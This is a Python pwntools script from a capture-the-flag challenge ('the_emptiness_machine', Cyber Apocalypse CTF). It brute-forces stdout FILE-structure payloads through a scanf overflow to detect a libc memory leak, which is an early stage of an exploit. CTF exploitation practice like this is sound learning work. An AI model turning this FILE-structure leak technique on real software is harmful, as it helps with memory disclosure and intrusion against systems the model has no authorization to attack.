from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

# We want to test different payloads sent to scanf("%40s", stdout)
# Payload layout:
# flags (4B) + pad (4B) + read_ptr (8B) + read_end (8B) + read_base (8B) + write_base (up to 8B)

# Note on scanf: scanf("%40s") skips initial whitespace and reads non-whitespace bytes.
# If bytes contain \x00, scanf reads them fine as long as they aren't whitespace (\x09, \x0a, \x0b, \x0c, \x0d, \x20).

for fl in [0xfbad1800, 0xfbad2887, 0xfbad1887]:
    for wb_low in [b"\x00", b"\x88", b"\x00\x45", b"\xc0"]:
        p = process([loader, '--library-path', libc_dir, elf.path])
        p.recvuntil(b": ")
        payload = p32(fl) + p32(0) + p64(0)*3 + wb_low
        print(f"Testing flag={hex(fl)}, payload len={len(payload)}, wb_low={repr(wb_low)}")
        p.sendline(payload)
        try:
            res = p.recv(timeout=1.5)
            print(f"  Received len={len(res)}: {repr(res[:64])}")
            if len(res) > 175:
                print(f"  *** EXTRA LEAK DETECTED! Total len={len(res)} ***")
                leak = res[175:]
                print(f"  Leak bytes: {repr(leak[:64])}")
                print(hexdump(leak))
        except Exception as e:
            print("  Exception:", e)
        p.close()
